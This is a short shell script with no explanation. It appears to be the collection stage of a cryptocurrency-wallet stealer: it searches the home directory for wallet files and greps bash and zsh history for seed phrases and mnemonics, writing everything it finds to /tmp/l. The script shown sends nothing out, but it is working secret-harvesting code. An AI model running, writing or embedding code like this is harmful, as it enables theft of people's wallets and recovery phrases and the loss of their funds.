#!/bin/sh
find "$HOME" -type f \( -name wallet.dat -o -name '*wallet*' \) 2>/dev/null > /tmp/l
grep -hiE 'seed phrase|mnemonic' ~/.bash_history ~/.zsh_history >> /tmp/l
